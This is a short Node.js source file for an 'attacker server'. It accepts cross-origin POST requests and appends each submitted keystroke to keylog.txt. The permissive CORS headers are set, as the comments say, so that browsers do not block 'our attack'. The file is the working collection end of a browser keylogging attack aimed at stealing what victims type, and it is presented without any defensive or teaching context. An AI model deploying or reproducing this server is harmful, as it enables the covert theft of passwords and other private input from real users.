const http = require('http');
const fs = require('fs');

const PORT = 4000;
const LOG_FILE = 'keylog.txt';

// creating the server
const server = http.createServer((req, res) => {
  // CORS headers - crucial so the browser doesn't block our attack
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  // handle preflight requests from the browser
  if (req.method === 'OPTIONS') {
    res.writeHead(200);
    return res.end();
  }

  // listen for the stolen keys
  if (req.method === 'POST') {
    let body = '';
    
    // collect the data chunks
    req.on('data', chunk => {
      body += chunk.toString();
    });
    
    req.on('end', () => {
      // append the stolen key to the text file
      fs.appendFile(LOG_FILE, body + '\n', (err) => {
        if (err) {
          // fs error 
          res.writeHead(500);
          return res.end('Server Error');
        }
        res.writeHead(200);
        res.end('Logged');
      });
    });
  } else {
    // ignore GET requests
    res.writeHead(404);
    res.end('Not Found');
  }
});

server.listen(PORT, () => {
  console.log(`Attacker server running on port ${PORT}`);
});